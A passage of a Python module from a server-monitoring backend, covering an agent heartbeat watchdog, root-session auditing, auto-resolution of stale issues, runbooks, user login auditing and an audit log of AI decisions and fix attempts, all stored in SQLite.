            logger.error(f"DB Error delete_agent: {e}")
            return False
        finally:
            if conn is not None: conn.close()

# ==============================================================================
# AGENT HEARTBEAT WATCHDOG
# ==============================================================================

def _utc(ts):
    dt = datetime.fromisoformat(ts.replace('Z', '+00:00'))
    return dt if dt.tzinfo else dt.replace(tzinfo=timezone.utc)


def silent_agents(conn, now, watching_since):
    """Marks the machines that went silent OFFLINE and returns those to report, as arguments of report_agent_offline.

    A machine whose last report came through a proxy (agent_relays) may be silent only because the proxy is. Its silence
    is then part of the finding of the proxy and its own finding waits in `offline_waits`:
      ''    it is not known yet whether the proxy lives, or (for a proxy) nobody has been told that it is silent
      time  the proxy was silent then; the machine gets its usual time to come back after that
    A heartbeat clears it, so a machine that stays silent always ends with a finding of its own.
    """
    from .state_issues_ignore import is_ignored
    global_timeout = int(getattr(config, 'AGENT_HEARTBEAT_TIMEOUT', 180))
    names = ("hostname", "status", "last_seen", "timeout", "muted", "maintenance", "stopped", "reason", "via", "waits")
    rows = [dict(zip(names, r)) for r in conn.execute(
        "SELECT hostname, status, last_seen, heartbeat_timeout, ignore_offline, maintenance_until, stopped_at, stop_reason, "
        "via_proxy, offline_waits FROM agents WHERE COALESCE(approved, 1) != 0")]
    silent = []
    for a in rows:
        a["timeout"] = int(a["timeout"]) if a["timeout"] else global_timeout
        if a["status"] != 'ONLINE':
            if a["waits"] is not None:
                silent.append(a)
            continue
        try:
            if silent_too_long(now, _utc(a["last_seen"]), watching_since, a["timeout"]):
                conn.execute("UPDATE agents SET status = 'OFFLINE' WHERE hostname = ?", (a["hostname"],))
                logger.info(f"Watchdog: Agent '{a['hostname']}' is now OFFLINE (timeout={a['timeout']}s).")
                a.update(status='OFFLINE', waits=None, new=True)
                silent.append(a)
        except Exception as parse_err:
            logger.error(f"Watchdog: Error parsing date for agent '{a['hostname']}': {parse_err}")

    proxies = {a["hostname"]: a for a in rows if a["hostname"] in config.AGENT_RELAYS}
    for name, a in proxies.items():      # an ignored finding tells nobody, just as a muted proxy
        a["muted"] = a["muted"] or is_ignored(f"AGENT|{name}|agent_offline")
    report = []
    for a in sorted(silent, key=lambda a: a["hostname"] not in proxies):       # proxies first, the others depend on them
        proxy = None if a["hostname"] in proxies else proxies.get(a["via"])
        waits, tell = None, False
        try:
            proxy_heard = _utc(proxy["last_seen"]) if proxy else None
        except Exception:
            proxy = None                 # nothing to compare with
        if a["muted"] or a["maintenance"] and str(a["maintenance"]) > now.isoformat():
            if a["hostname"] in proxies:
                waits = ''
            elif not a["muted"]:
                waits = a["waits"]
        elif not proxy or proxy["status"] != 'ONLINE' and proxy["muted"] and proxy["waits"] is not None:
            tell = True                  # nobody is told about a muted proxy, so its machines speak for themselves
        elif proxy["status"] != 'ONLINE':
            waits = now.isoformat()
        elif a["waits"]:
            tell = silent_too_long(now, _utc(a["waits"]), watching_since, a["timeout"])
            waits = None if tell else a["waits"]
        else:                            # the proxy lives when it was heard after this machine ran out of its time
            tell = silent_too_long(proxy_heard, _utc(a["last_seen"]), watching_since, a["timeout"])
            waits = None if tell else ''
        if waits != a["waits"] or a.get("new"):
            conn.execute("UPDATE agents SET offline_waits = ? WHERE hostname = ?", (waits, a["hostname"]))
            a["waits"] = waits
        if tell:
            behind = sorted(m["hostname"] for m in rows if m["via"] == a["hostname"] and not m["muted"]
                            and m["hostname"] not in proxies) if a["hostname"] in proxies else ()
            report.append((a["hostname"], a["last_seen"], a["stopped"], a["reason"], behind))
    return report


_PRUNE_SETTING = "daily_prune_date"
_pruned_on = ""


def daily_prune():
    """Once a day: issue history, closed root sessions, the action audit. The day is kept in the database: a counter in
    memory started again at every restart, so a server restarted more often than once a day never pruned."""
    global _pruned_on
    today = datetime.now(timezone.utc).date().isoformat()
    if _pruned_on == today:
        return False
    if get_setting(_PRUNE_SETTING) != today:
        days = int(getattr(config, 'ISSUE_HISTORY_RETENTION_DAYS', 90))
        # a long write transaction MUST hold db_lock, otherwise it runs concurrently with agent ingest → SQLITE_BUSY
        with db_lock:
            conn = _get_conn()
            try:
                conn.execute("DELETE FROM issue_history WHERE julianday(resolved_at) < julianday('now', ?)",
                             (f'-{days} days',))
                conn.execute("DELETE FROM root_audit WHERE is_active=0 AND connected_at < datetime('now', '-30 days')")
                conn.execute("DELETE FROM action_audit WHERE julianday(at) < julianday('now', '-90 days')")
                conn.commit()
            finally:
                conn.close()
        set_setting(_PRUNE_SETTING, today)
        logger.info(f"Daily pruning: issue_history (>{days}d), root_audit, action_audit cleaned.")
    _pruned_on = today
    return True


def agent_watchdog_loop():
    from datetime import datetime, timezone
    
    logger.info("Agent Watchdog started.")
    watching_since = datetime.now(timezone.utc)
    
    while not shutdown_event.is_set():
        pulse.tick("watchdog of agents", 900)
        time.sleep(60) 
        
        _new_offline = []
        try:
            now = datetime.now(timezone.utc)
            with db_lock:
                conn = _get_conn()
                try:
                    _new_offline = silent_agents(conn, now, watching_since)

                    # Auto-expire fail2ban bans older than 1 hour
                    try:
                        c2 = conn.execute(
                            "SELECT key, last_seen FROM problems "
                            "WHERE key LIKE '%|fail2ban' OR key LIKE '%|fail2ban_honeypot'"
                        )
                        for key, last_seen_str in c2.fetchall():
                            try:
                                clean = (last_seen_str or '').replace('Z', '+00:00')
                                ls_dt = datetime.fromisoformat(clean)
                                if ls_dt.tzinfo is None:
                                    ls_dt = ls_dt.replace(tzinfo=timezone.utc)
                                if (now - ls_dt).total_seconds() > 3600:
                                    conn.execute("DELETE FROM problems WHERE key=?", (key,))
                                    conn.execute(
                                        "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                                        (key,)
                                    )
                                    logger.info(f"Watchdog: Auto-expired fail2ban problem '{key}' (>1h)")
                            except Exception as fe:
                                logger.error(f"Watchdog: fail2ban expire error for '{key}': {fe}")
                        conn.commit()
                    except Exception as fe2:
                        logger.error(f"Watchdog: fail2ban cleanup error: {fe2}")

                    # Close root sessions the detector stopped reporting.
                    # Without this they stay is_active=1 forever — pruning deletes only
                    # is_active=0, so it skips them. COALESCE for records
                    # from before the last_seen column existed.
                    try:
                        _stale_min = int(getattr(config, 'ROOT_AUDIT_STALE_MINUTES', 30))
                        cur = conn.execute(
                            "UPDATE root_audit SET disconnected_at = ?, is_active = 0 "
                            "WHERE is_active = 1 AND julianday(COALESCE(last_seen, connected_at)) "
                            "      < julianday('now', ?)",
                            (now.isoformat(), f'-{_stale_min} minutes')
                        )
                        if cur.rowcount:
                            logger.info(f"Watchdog: closed {cur.rowcount} root sessions without confirmation >{_stale_min} min")
                        conn.commit()
                    except Exception as ra_err:
                        logger.error(f"Watchdog: root_audit stale cleanup error: {ra_err}")
                finally:
                    conn.close()

        except Exception as e:
            logger.error(f"Agent watchdog main loop error: {e}")

        try:
            from . import aegis_health
            aegis_health.check_silent(watching_since)
        except Exception as e:
            logger.error(f"Watchdog: Aegis sensors: {e}")

        try:
            from . import aegis_block
            aegis_block.reconcile_async()
        except Exception as e:
            logger.error(f"Watchdog: blocks of the router: {e}")

        # The finding only outside db_lock — save_problem takes the lock itself.
        for _h, *_facts in _new_offline:
            try:
                report_agent_offline(_h, *_facts)
            except Exception as e:
                logger.error(f"Watchdog: offline finding for '{_h}' failed: {e}")

        try:
            from . import late_reports
            late_reports.announce(int(time.time()))
        except Exception as e:
            logger.error(f"Watchdog: late criticals: {e}")

        try:
            daily_prune()
        except Exception as pe:
            logger.error(f"Watchdog daily pruning error: {pe}")

agent_watchdog_thread = threading.Thread(target=agent_watchdog_loop, daemon=True, name="Agent-Watchdog")
agent_watchdog_thread.start()

# NOTE: There used to be one more thread here that periodically set
# selected agents — by a pattern of their name — ONLINE regardless of
# whether anything had arrived from them. The state thereby stopped reflecting reality:
# such an agent could be completely unreachable and shine as alive in the UI.
# Only a heartbeat actually received in ingest may set the state, and it is
# written only after the token has been verified.

# Root monitor report: "🟢 [ACTIVE] pts/0 from 10.0.0.14 (since 2026-08-20 11:47)".
# The agent may put notes about the address between the IP and the login time:
# "(no PTR)", "(host.example)", "(host.example, PTR mismatch)". Without skipping them
# `since` was lost, the report time was used instead, and every report closed the
# session and opened it again.
_ROOT_SESSION_RE = re.compile(
    r'\b(?P<tty>(?:pts/|tty)\d+)\s+from\s+(?P<ip>[^\s(]+)'
    r'(?:\s*\((?!since\b)[^)]*\))*'
    r'(?:\s*\(since\s+(?P<since>[^)]+)\))?', re.I)


def merge_root_sessions(parsed: list, structured) -> list:
    """Adds login details from the agent's structured list (041+) to the sessions
    parsed from the report text, pairing by (tty, ip)."""
    if not isinstance(structured, list):
        return parsed
    by_tty_ip = {(str(x.get('tty')), str(x.get('ip'))): x for x in structured if isinstance(x, dict)}
    out = []
    for p in parsed:
        x = by_tty_ip.get((p['tty'], p['ip'])) or {}
        out.append(dict(p, **{k: str(x[k])[:200] for k in ('auth', 'key_type', 'key_fp', 'key_owner', 'key_account')
                              if x.get(k)}))
    return out


def parse_root_sessions(msg_text: str) -> list:
    """Parses the root monitor report into individual sessions.

    Returns [{'tty', 'ip', 'since'}]. `since` is the login time reported by the agent,
    not the report time — only from it does the real session length follow.
    """
    out = []
    for m in _ROOT_SESSION_RE.finditer(msg_text or ''):
        ip = m.group('ip')
        if ip.lower().startswith('tmux'):
            ip = "Neznámá IP"
        out.append({
            'tty': m.group('tty'),
            'ip': ip,
            'since': (m.group('since') or '').strip(),
        })
    return out


def _normalize_since(since: str, fallback: str) -> str:
    """"2026-08-20 11:47" -> "2026-08-20T11:47:00". Unparseable -> fallback.

    The agent sends time without a zone, so we do not attach one either — passing
    local time off as UTC would shift the session length by the machine's offset.
    """
    s = (since or '').strip().replace(' ', 'T')
    if re.fullmatch(r'\d{4}-\d{2}-\d{2}T\d{2}:\d{2}(:\d{2})?', s):
        return s if len(s) > 16 else s + ':00'
    # Newer `who` (Debian 13) writes "Dec  9 17:18" without a year.
    try:
        t = datetime.strptime(" ".join((since or "").split()), "%b %d %H:%M")
        local_now = datetime.now()
        t = t.replace(year=local_now.year)
        if t > local_now.replace(microsecond=0) + timedelta(days=1):
            t = t.replace(year=local_now.year - 1)
        return t.strftime("%Y-%m-%dT%H:%M:00")
    except ValueError:
        return fallback


def reconcile_root_sessions(conn, hostname: str, sessions: list, now: str) -> tuple:
    """Reconciles reported root sessions with the DB state. Returns (new, confirmed, closed).

    An ongoing session is only confirmed (`last_seen`), a new one is inserted, and sessions
    the agent stopped reporting are closed. Previously on every report all active
    records of the host were closed and inserted again: the table grew by hundreds of rows
    per hour (105 thousand rows in a few months; the session history was in
    fact a history of polls) and `connected_at` was reset, so the session length
    showed the time since the last report instead of since login.
    """
    rows = conn.execute(
        "SELECT id, tty, connected_at FROM root_audit WHERE server = ? AND is_active = 1",
        (hostname,)
    ).fetchall()
    existing = {(r[1], r[2]): r[0] for r in rows}

    seen, new_count = set(), 0
    for s in sessions:
        connected_at = _normalize_since(s['since'], now)
        ident = (s['tty'], connected_at)
        seen.add(ident)
        row_id = existing.get(ident)
        auth = [s.get(k) or None for k in ('auth', 'key_type', 'key_fp', 'key_owner', 'key_account')]
        if row_id is not None:
            # Only fill in login details — an older agent does not send them.
            conn.execute("UPDATE root_audit SET last_seen = ?, ip = ?, auth_method = COALESCE(?, auth_method), "
                         "key_type = COALESCE(?, key_type), key_fp = COALESCE(?, key_fp), "
                         "key_owner = COALESCE(?, key_owner), key_account = COALESCE(?, key_account) WHERE id = ?",
                         (now, s['ip'], *auth, row_id))
        else:
            conn.execute(
                "INSERT INTO root_audit (server, ip, tty, connected_at, is_active, last_seen, origin, "
                "auth_method, key_type, key_fp, key_owner, key_account) "
                "VALUES (?, ?, ?, ?, 1, ?, 'agent', ?, ?, ?, ?, ?)",
                (hostname, s['ip'], s['tty'], connected_at, now, *auth)
            )
            new_count += 1

    stale = [rid for ident, rid in existing.items() if ident not in seen]
    for rid in stale:
        conn.execute("UPDATE root_audit SET disconnected_at = ?, is_active = 0 WHERE id = ?",
                     (now, rid))
    return new_count, len(seen) - new_count, len(stale)


def reconcile_agent_issues(hostname: str, reported_keys: set) -> list:
    """After each agent ingest: resolve active issues not in reported_keys.

    missing_count is incremented each time an issue is absent from the report.
    When it reaches AUTO_RESOLVE_MISSING_COUNT the issue is auto-resolved.
    Returns list of auto-resolved keys.
    """
    from .state_issues import _archive_problem
    threshold = getattr(config, 'AUTO_RESOLVE_MISSING_COUNT', 3)
    resolved = []
    from .state_issues_lifecycle import needs_human, mark_security_cleared
    silent = []                              # protected findings the agent stopped reporting: noted, never closed
    try:
        with db_lock:
            conn = _get_conn()
            try:
                rows = conn.execute(
                    "SELECT key, missing_count FROM problems "
                    "WHERE status = 'active' AND key >= ? AND key < ?",
                    prefix_range(f"AGENT|{hostname}|")
                ).fetchall()
                for row_key, m_count in rows:
                    if row_key in reported_keys:
                        if (m_count or 0) > 0:
                            conn.execute("UPDATE problems SET missing_count=0 WHERE key=?", (row_key,))
                    else:
                        new_count = (m_count or 0) + 1
                        if new_count >= threshold and needs_human(row_key):
                            conn.execute("UPDATE problems SET missing_count=? WHERE key=?", (new_count, row_key))
                            if new_count == threshold:
                                silent.append(row_key)
                        elif new_count >= threshold:
                            _archive_problem(conn, row_key, reason='agent_report_ok')
                            conn.execute(
                                "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                                (row_key,)
                            )
                            conn.execute("DELETE FROM problems WHERE key=?", (row_key,))
                            resolved.append(row_key)
                            logger.info(f"Auto-resolved (missing {new_count}x): {row_key}")
                        else:
                            conn.execute(
                                "UPDATE problems SET missing_count=? WHERE key=?",
                                (new_count, row_key)
                            )
                conn.commit()
            finally:
                conn.close()
    except Exception as e:
        logger.error(f"reconcile_agent_issues error: {e}")
    for key in silent:
        mark_security_cleared(key, message="no longer reported by the agent")
    return resolved


# What is not said again with every report of the machine's agent (findings from collected logs and jobs of the server,
# single events of the alert bridge and of hardware devices) may come once a day: the clock leaves it that long.
DAILY_SOURCE_HOURS = 26


def auto_resolve_old_problems(days: int = 7):
    """Housekeeping: delete old resolved problems and time-based resolve stale active issues.

    Per-channel expiry from config.ISSUE_EXPIRY_DAYS: {channel: days}.
    Falls back to global AUTO_RESOLVE_HOURS for ONLINE-agent issues.
    """
    from .state_issues import _archive_problem
    from .state_issues_lifecycle import clock_may_close, of_silent_agent, silent_hosts
    with db_lock:
        try:
            conn = _get_conn()
            c = conn.cursor()
            # Purge old resolved/deleted problems; an open (acknowledged) finding only a person may close stays
            old = c.execute(
                "SELECT key, status FROM problems WHERE julianday(last_seen) < julianday('now', ?) AND status NOT IN ('active', 'validating')",
                (f'-{days} days',)
            ).fetchall()
            purge = [(k,) for k, st in old if st in ('resolved', 'deleted') or clock_may_close(k)]
            c.executemany("DELETE FROM problems WHERE key=?", purge)
            deleted = len(purge)
            conn.commit()

            # Per-channel expiry (025): active issues older than channel threshold → auto-resolve
            expiry_map = getattr(config, 'ISSUE_EXPIRY_DAYS', {})
            expiry_resolved = 0
            silent = silent_hosts(conn)
            for channel, exp_days in expiry_map.items():
                try:
                    exp_secs = int(float(exp_days) * 86400)  # SQLite: whole seconds
                    stale_ch = conn.execute(
                        "SELECT key FROM problems WHERE status='active' AND LOWER(channel_type)=? "
                        "AND julianday(replace(last_seen,'T',' ')) < julianday('now', ?)",
                        (channel.lower(), f'-{exp_secs} seconds')
                    ).fetchall()
                    for (key,) in stale_ch:
                        if not clock_may_close(key) or of_silent_agent(key, silent):
                            continue
                        _archive_problem(conn, key, reason='channel_expiry')
                        conn.execute(
                            "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                            (key,)
                        )
                        conn.execute("DELETE FROM problems WHERE key=?", (key,))
                        expiry_resolved += 1
                except Exception as e:
                    logger.error(f"auto_resolve expiry channel={channel}: {e}")
            if expiry_resolved:
                logger.info(f"auto_resolve: issue_expiry removed {expiry_resolved} issues (per-channel)")
            conn.commit()

            # Time-based auto-resolve: active issues of ONLINE agents not mentioned for N hours of the agent's reporting
            # (counted up to its last report, so a server that was down closes nothing before the agent speaks again).
            hours = getattr(config, 'AUTO_RESOLVE_HOURS', 4)
            stale = conn.execute("""
                SELECT p.key FROM problems p
                WHERE p.status = 'active'
                  AND EXISTS (
                      SELECT 1 FROM agents a
                      WHERE a.status = 'ONLINE' AND COALESCE(a.approved, 1) != 0
                        AND a.hostname = COALESCE(NULLIF(p.host, ''),
                                 CASE WHEN json_valid(p.details) THEN json_extract(p.details, '$.host') END)
                        AND julianday(p.last_seen) < julianday(COALESCE(a.last_seen, 'now'),
                                CASE WHEN p.key LIKE 'AGENT|%' AND COALESCE(a.category, '') NOT IN ('alert', 'hw')
                                     THEN ? ELSE ? END)
                  )
            """, (f'-{hours} hours', f'-{max(hours, DAILY_SOURCE_HOURS)} hours')).fetchall()
            stale = [row for row in stale if clock_may_close(row[0])]
            for (key,) in stale:
                _archive_problem(conn, key, reason='agent_silent')
                conn.execute(
                    "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                    (key,)
                )
                conn.execute("DELETE FROM problems WHERE key=?", (key,))
            if stale:
                logger.info(f"auto_resolve: time-based removed {len(stale)} stale issues (>{hours}h no update)")

            conn.commit()
            conn.close()
            if deleted:
                logger.info(f"auto_resolve: purged {deleted} old resolved problems")
        except Exception as e:
            logger.error(f"auto_resolve_old_problems error: {e}")

def get_runbook(issue_type: str) -> dict | None:
    try:
        conn = _get_conn()
        row = conn.execute(
            "SELECT id, issue_type, plugin, channel, content, created_by, updated_at FROM runbooks WHERE issue_type=?",
            (issue_type,)
        ).fetchone()
        conn.close()
        if row:
            return dict(zip(['id','issue_type','plugin','channel','content','created_by','updated_at'], row))
    except Exception as e:
        logger.error(f"get_runbook: {e}")
    return None

def save_runbook(issue_type: str, content: str, plugin: str = '', channel: str = '', created_by: str = 'AI') -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO runbooks (issue_type, plugin, channel, content, created_by, updated_at) VALUES (?,?,?,?,?,datetime('now')) "
                "ON CONFLICT(issue_type) DO UPDATE SET content=excluded.content, updated_at=excluded.updated_at, created_by=excluded.created_by",
                (issue_type, plugin, channel, content, created_by)
            )
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"save_runbook: {e}")
            return False

def list_runbooks() -> list:
    with db_lock:
        try:
            conn = _get_conn()
            conn.row_factory = sqlite3.Row
            rows = conn.execute("SELECT id, issue_type, plugin, channel, created_by, updated_at FROM runbooks ORDER BY updated_at DESC").fetchall()
            conn.close()
            return [dict(r) for r in rows]
        except Exception as e:
            logger.error(f"list_runbooks: {e}")
            return []

def delete_runbook(runbook_id: int) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM runbooks WHERE id=?", (runbook_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"delete_runbook: {e}")
            return False

def get_agent_labels(hostname: str) -> dict:
    """Return labels dict for an agent. Always returns a dict."""
    try:
        conn = _get_conn()
        row = conn.execute("SELECT labels FROM agents WHERE hostname=?", (hostname,)).fetchone()
        conn.close()
        if row and row[0]:
            return json.loads(row[0])
    except Exception:
        pass
    return {}


def set_agent_labels(hostname: str, labels: dict) -> bool:
    """Set labels dict for an agent. Merges with existing labels."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET labels=? WHERE hostname=?",
                         (json.dumps(labels), hostname))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"set_agent_labels error: {e}")
            return False


def get_all_user_roles() -> list:
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        rows = conn.execute("SELECT username, role, updated_at FROM user_roles ORDER BY username").fetchall()
        conn.close()
        return [{"username": r['username'], "role": r['role'], "updated_at": r['updated_at'], "source": "db"} for r in rows]
    except Exception as e:
        logger.error(f"get_all_user_roles: {e}")
        return []

def set_user_role(username: str, role: str):
    with db_lock:
        try:
            conn = _get_conn()
            now = datetime.now(timezone.utc).isoformat()
            conn.execute(
                "INSERT INTO user_roles (username, role, updated_at) VALUES (?, ?, ?) "
                "ON CONFLICT(username) DO UPDATE SET role=excluded.role, updated_at=excluded.updated_at",
                (username, role, now)
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"set_user_role: {e}")

def delete_user_role(username: str):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM user_roles WHERE username = ?", (username,))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"delete_user_role: {e}")

def user_audit_login(username: str, ip: str = '', auth_source: str = 'local'):
    """Records a login. Called from the single place every login passes through.

    Thanks to this, even an LDAP user whose role nobody set manually has a record —
    `user_roles` contains only those whose role someone changed.
    """
    with db_lock:
        try:
            now = datetime.now(timezone.utc).isoformat()
            conn = _get_conn()
            is_new = conn.execute("SELECT 1 FROM user_audit WHERE username = ? AND login_count > 0",
                                  (username,)).fetchone() is None
            conn.execute(
                "INSERT INTO user_audit (username, auth_source, first_seen, last_login, last_ip, login_count) "
                "VALUES (?,?,?,?,?,1) "
                "ON CONFLICT(username) DO UPDATE SET "
                "  last_login=excluded.last_login, last_ip=excluded.last_ip, "
                "  auth_source=excluded.auth_source, "
                "  login_count=user_audit.login_count+1",
                (username, auth_source, now, now, ip)
            )
            conn.commit()
            conn.close()
            return is_new
        except Exception as e:
            logger.error(f"user_audit_login: {e}")
    return False

def user_audit_seen(username: str, ip: str = '', auth_source: str = 'ldap'):
    """An account that proved its password but has no role: listed, but not counted as a login."""
    with db_lock:
        try:
            now = datetime.now(timezone.utc).isoformat()
            conn = _get_conn()
            conn.execute("INSERT INTO user_audit (username, auth_source, first_seen, last_login, last_ip, login_count) "
                         "VALUES (?,?,?,?,?,0) ON CONFLICT(username) DO UPDATE SET "
                         "last_login=excluded.last_login, last_ip=excluded.last_ip", (username, auth_source, now, now, ip))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"user_audit_seen: {e}")

def user_audit_add_online(username: str, seconds: int):
    """Adds the served session time. Ignores negative or nonsensical values."""
    if not username or seconds <= 0 or seconds > 86400 * 7:
        return
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE user_audit SET online_seconds = online_seconds + ? WHERE username = ?",
                         (int(seconds), username))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"user_audit_add_online: {e}")

def get_user_audit() -> list:
    """User audit including the currently set role and the number of live sessions."""
    try:
        conn = _get_conn()
        # No row_factory: `sqlite3` here is the stdlib, but __main__ injects
        # pysqlite3 into sys.modules, so the connection is pysqlite3 and the stdlib
        # sqlite3.Row rejects it ("Row() argument 1 must be sqlite3.Cursor").
        # In production it works only by luck of import order. So column names
        # are taken from the cursor.
        cur = conn.execute(
            "SELECT a.username, a.auth_source, a.first_seen, a.last_login, a.last_ip, "
            "       a.login_count, a.online_seconds, r.role, "
            "       (SELECT COUNT(*) FROM active_sessions s WHERE s.username = a.username) AS active_sessions "
            "FROM user_audit a LEFT JOIN user_roles r ON r.username = a.username "
            "ORDER BY a.last_login DESC"
        )
        cols = [c[0] for c in cur.description]
        rows = [dict(zip(cols, r)) for r in cur.fetchall()]
        conn.close()
        return rows
    except Exception as e:
        logger.error(f"get_user_audit: {e}")
        return []

def get_setting(key: str, default=None):
    try:
        conn = _get_conn()
        row = conn.execute("SELECT value FROM kv_settings WHERE key=?", (key,)).fetchone()
        conn.close()
        return row[0] if row else default
    except Exception as e:
        logger.error(f"get_setting: {e}")
        return default

def set_setting(key: str, value: str):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO kv_settings(key, value, updated_at) VALUES(?,?,datetime('now')) "
                "ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
                (key, value)
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"set_setting: {e}")

def log_webhook_delivery(url: str, event: str, status_code=None, ok: bool = False,
                         latency_ms=None, error: str = ''):
    """406: Records an outbound webhook delivery (max 500 records)."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO webhook_deliveries (url, event, status_code, ok, latency_ms, error) "
                "VALUES (?,?,?,?,?,?)",
                (url[:300], event[:60], status_code, 1 if ok else 0, latency_ms, error[:200])
            )
            conn.execute(
                "DELETE FROM webhook_deliveries WHERE id NOT IN "
                "(SELECT id FROM webhook_deliveries ORDER BY id DESC LIMIT 500)"
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.debug(f"log_webhook_delivery: {e}")

def get_webhook_deliveries(limit: int = 100) -> list:
    try:
        conn = _get_conn()
        rows = conn.execute(
            "SELECT url, event, status_code, ok, latency_ms, error, created_at "
            "FROM webhook_deliveries ORDER BY id DESC LIMIT ?", (limit,)
        ).fetchall()
        conn.close()
        cols = ['url', 'event', 'status_code', 'ok', 'latency_ms', 'error', 'created_at']
        return [dict(zip(cols, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_webhook_deliveries: {e}")
        return []

_AUDIT_COLS = ['id', 'kind', 'model', 'problem_key', 'host', 'prompt', 'response',
               'outcome', 'executed', 'suspicious', 'username', 'created_at']

# Prompts and responses can be long; we store only enough to understand the decision
# in retrospect, not so much that the DB grows forever.
_AUDIT_PROMPT_MAX = 4000
_AUDIT_RESPONSE_MAX = 4000


def record_ai_decision(kind: str, prompt: str = '', response: str = '', model: str = '',
                       problem_key: str = '', host: str = '', outcome: str = '',
                       executed: bool = False, suspicious: bool = False,
                       username: str = '') -> int | None:
    """545: Records what the model received, what it returned and what came of it."""
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute(
                "INSERT INTO ai_audit (kind, model, problem_key, host, prompt, response, "
                "outcome, executed, suspicious, username) VALUES (?,?,?,?,?,?,?,?,?,?)",
                (str(kind)[:32], str(model)[:64], str(problem_key)[:200], str(host)[:100],
                 str(prompt or '')[:_AUDIT_PROMPT_MAX], str(response or '')[:_AUDIT_RESPONSE_MAX],
                 str(outcome)[:500], 1 if executed else 0, 1 if suspicious else 0,
                 str(username)[:64]))
            conn.commit()
            rid = cur.lastrowid
            conn.close()
            return rid
        except Exception as e:
            logger.error(f"record_ai_decision: {e}")
            return None


def update_ai_decision(audit_id: int, outcome: str = '', executed: bool | None = None) -> bool:
    """545: Fills in how the decision turned out (the intervention happens only after the write)."""
    with db_lock:
        try:
            conn = _get_conn()
            if executed is None:
                conn.execute("UPDATE ai_audit SET outcome=? WHERE id=?",
                             (str(outcome)[:500], int(audit_id)))
            else:
                conn.execute("UPDATE ai_audit SET outcome=?, executed=? WHERE id=?",
                             (str(outcome)[:500], 1 if executed else 0, int(audit_id)))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"update_ai_decision: {e}")
            return False


def get_ai_audit(kind: str = '', problem_key: str = '', limit: int = 50,
                 only_executed: bool = False) -> list:
    """545: Look up AI decisions."""
    try:
        where, params = [], []
        if kind:
            where.append("kind=?"); params.append(str(kind))
        if problem_key:
            where.append("problem_key=?"); params.append(str(problem_key))
        if only_executed:
            where.append("executed=1")
        clause = (" WHERE " + " AND ".join(where)) if where else ""
        params.append(int(limit))
        conn = _get_conn()
        try:
            rows = conn.execute(
                f"SELECT {','.join(_AUDIT_COLS)} FROM ai_audit{clause} "
                "ORDER BY id DESC LIMIT ?", params).fetchall()
        finally:
            conn.close()
        return [dict(zip(_AUDIT_COLS, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_ai_audit: {e}")
        return []


def prune_ai_audit(days: int = 90) -> int:
    """545: The audit must not pile up forever."""
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute("DELETE FROM ai_audit WHERE created_at < datetime('now', ?)",
                               (f'-{int(days)} days',))
            conn.commit()
            n = cur.rowcount
            conn.close()
            return n
        except Exception as e:
            logger.error(f"prune_ai_audit: {e}")
            return 0


_FIX_COLS = ['id', 'problem_key', 'host', 'plugin_name', 'command', 'applied_by',
             'applied_at', 'verify_after', 'status', 'verdict_detail', 'verified_at']


def record_fix_attempt(problem_key: str, command: str, host: str = '',
                       plugin_name: str = '', applied_by: str = '',
                       wait_min: int | None = None) -> int | None:
    """486: Records an intervention to be verified later. Returns the attempt id."""
    from . import fix_verify
    from datetime import datetime, timezone
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute(
                "INSERT INTO fix_attempts (problem_key, host, plugin_name, command, "
                "applied_by, applied_at, verify_after) VALUES (?,?,?,?,?,?,?)",
                (str(problem_key)[:200], str(host)[:100], str(plugin_name)[:100],
                 str(command)[:1000], str(applied_by)[:64],
                 datetime.now(timezone.utc).isoformat(), fix_verify.wait_until(wait_min))
            )
            conn.commit()
            rid = cur.lastrowid
            conn.close()
            return rid
        except Exception as e:
            logger.error(f"record_fix_attempt: {e}")
            return None


def get_pending_fix_attempts(limit: int = 100) -> list:
    """486: Attempts waiting for evaluation."""
    try:
        conn = _get_conn()
        try:
            rows = conn.execute(
                f"SELECT {','.join(_FIX_COLS)} FROM fix_attempts "
                "WHERE status='pending' ORDER BY verify_after LIMIT ?", (int(limit),)
            ).fetchall()
        finally:
            conn.close()
        return [dict(zip(_FIX_COLS, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_pending_fix_attempts: {e}")
        return []


def get_fix_attempts(problem_key: str = '', limit: int = 50) -> list:
    """486: Intervention history — for a specific issue, or the latest across all."""
    try:
        conn = _get_conn()
        try:
            if problem_key:
                rows = conn.execute(
                    f"SELECT {','.join(_FIX_COLS)} FROM fix_attempts "
                    "WHERE problem_key=? ORDER BY id DESC LIMIT ?",
                    (str(problem_key), int(limit))).fetchall()
            else:
                rows = conn.execute(
                    f"SELECT {','.join(_FIX_COLS)} FROM fix_attempts "
                    "ORDER BY id DESC LIMIT ?", (int(limit),)).fetchall()
        finally:
